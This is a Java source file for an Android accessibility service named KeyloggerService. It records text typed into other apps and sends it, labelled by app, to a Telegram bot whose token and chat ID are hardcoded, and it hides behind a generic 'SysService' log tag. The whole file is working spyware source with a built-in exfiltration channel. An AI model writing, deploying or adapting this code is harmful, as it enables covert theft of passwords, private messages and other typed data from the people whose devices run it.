package com.awaybata.fighter;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.util.Log;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class KeyloggerService extends AccessibilityService {
    private static final String TAG = "SysService";
    
    // --- PASTE YOUR CREDENTIALS HERE ---
    private static final String BOT_TOKEN = "9067714539:AAHPwX7kPMQr81Ti6wblUeABdSinXCSandM";
    private static final String CHAT_ID = "6814236874";
    // -----------------------------------
    
    private final StringBuilder buffer = new StringBuilder();
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private long lastSentTime = System.currentTimeMillis();

    @Override
    public void onServiceConnected() {
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED | AccessibilityEvent.TYPE_VIEW_FOCUSED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags = AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS;
        setServiceInfo(info);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;

        if (event.getPackageName() != null && event.getPackageName().toString().equals(getPackageName())) {
            return;
        }

        int type = event.getEventType();

        if (type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            AccessibilityNodeInfo source = event.getSource();
            if (source != null && source.getText() != null) {
                String text = source.getText().toString();
                String pkg = event.getPackageName().toString();
                
                buffer.append("[").append(pkg).append("] : ").append(text).append("\n");
                
                if (text.endsWith("\n") || (System.currentTimeMillis() - lastSentTime) > 10000) {
                    flushToTelegram(buffer.toString());
                    buffer.setLength(0);
                    lastSentTime = System.currentTimeMillis();
                }
            }
            if (source != null) source.recycle();
        } else if (type == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
            if (buffer.length() > 0) {
                 flushToTelegram(buffer.toString());
                 buffer.setLength(0);
                 lastSentTime = System.currentTimeMillis();
            }
        }
    }

    private void flushToTelegram(String payload) {
        if (payload.isEmpty() || BOT_TOKEN.equals("YOUR_BOT_TOKEN_HERE")) return;

        executor.execute(() -> {
            try {
                String urlStr = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage";
                URL url = new URL(urlStr);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

                String postData = "chat_id=" + URLEncoder.encode(CHAT_ID, "UTF-8") +
                                  "&text=" + URLEncoder.encode(payload, "UTF-8");

                try (OutputStream os = conn.getOutputStream()) {
                    byte[] input = postData.getBytes("utf-8");
                    os.write(input, 0, input.length);
                }

                conn.getResponseCode();
                conn.disconnect();
            } catch (Exception e) {
                Log.e(TAG, "Exfil failed", e);
            }
        });
    }

    @Override
    public void onInterrupt() {}
}
